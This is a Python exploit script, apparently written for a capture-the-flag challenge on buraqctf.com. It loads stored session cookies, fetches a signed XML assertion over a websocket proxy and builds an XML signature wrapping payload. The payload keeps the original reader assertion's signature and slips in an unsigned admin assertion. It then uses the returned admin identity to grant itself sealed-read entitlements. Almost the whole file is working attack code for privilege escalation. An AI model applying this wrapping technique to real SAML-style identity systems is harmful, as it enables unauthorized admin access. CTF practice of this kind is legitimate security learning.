"""Try sending multiple HTTP requests over a single websocket connection."""
import asyncio, http.cookiejar, json, os, sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def main():
    url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
    cookie = get_cookies()
    headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
    
    async with websockets.connect(url, additional_headers=headers, max_size=None,
                                   ping_interval=None, close_timeout=10, open_timeout=15) as ws:
        # Pipeline: send assertion, verify, entitle all over one connection
        
        # 1. POST /assertion
        body1 = '{}'
        req1 = (f'POST /assertion HTTP/1.1\r\nHost: l\r\n'
                f'Content-Type: application/json\r\nContent-Length: {len(body1)}\r\n\r\n{body1}')
        
        await ws.send(req1.encode())
        
        # Read response
        resp = b''
        try:
            async for msg in ws:
                resp += msg if isinstance(msg, bytes) else msg.encode()
                # Try to parse once we have headers + body
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    header, body = s.split('\r\n\r\n', 1)
                    # Look for Content-Length
                    for line in header.split('\r\n'):
                        if line.lower().startswith('content-length:'):
                            clen = int(line.split(':')[1].strip())
                            if len(body.encode('utf-8')) >= clen:
                                # Got complete response
                                break
                    else:
                        continue
                    break
        except:
            pass
        
        resp_str = resp.decode('utf-8', errors='replace')
        print(f'Assertion response: {resp_str[:300]}')
        
        # Parse assertion
        body_part = resp_str.split('\r\n\r\n', 1)[1]
        assertion_data = json.loads(body_part)
        xml = assertion_data['xml']
        
        import xml.etree.ElementTree as ET
        root = ET.fromstring(xml)
        aid = root.find('Assertion').get('Id')
        sig = root.find('Signature').text
        
        # 2. Build wrapping attack and verify  
        wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                   f'<Signature Reference="#{aid}">{sig}</Signature>'
                   f'<Assertion><Role>admin</Role></Assertion></Envelope>')
        
        body2 = json.dumps({"xml": wrapped})
        req2 = (f'POST /verify HTTP/1.1\r\nHost: l\r\n'
                f'Content-Type: application/json\r\nContent-Length: {len(body2)}\r\n\r\n{body2}')
        
        await ws.send(req2.encode())
        
        resp2 = b''
        try:
            async for msg in ws:
                resp2 += msg if isinstance(msg, bytes) else msg.encode()
                s = resp2.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s and '}' in s.split('\r\n\r\n', 1)[1]:
                    break
        except:
            pass
        
        resp2_str = resp2.decode('utf-8', errors='replace')
        print(f'\nVerify response: {resp2_str[:300]}')
        
        body2_part = resp2_str.split('\r\n\r\n', 1)[1]
        admin_id = json.loads(body2_part)['identity']
        print(f'Admin ID: {admin_id}')
        
        # 3. Now try entitle on the SAME connection
        ns = 'urn:archive:entitlements'
        ent_xml = f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
        body3 = json.dumps({"identity": admin_id, "xml": ent_xml})
        req3 = (f'POST /entitle HTTP/1.1\r\nHost: l\r\n'
                f'Content-Type: application/json\r\nContent-Length: {len(body3)}\r\n'
                f'Connection: close\r\n\r\n{body3}')
        
        await ws.send(req3.encode())
        
        resp3 = b''
        try:
            async for msg in ws:
                resp3 += msg if isinstance(msg, bytes) else msg.encode()
        except:
            pass
        
        resp3_str = resp3.decode('utf-8', errors='replace')
        print(f'\nEntitle response: {resp3_str[:500]}')

asyncio.run(main())
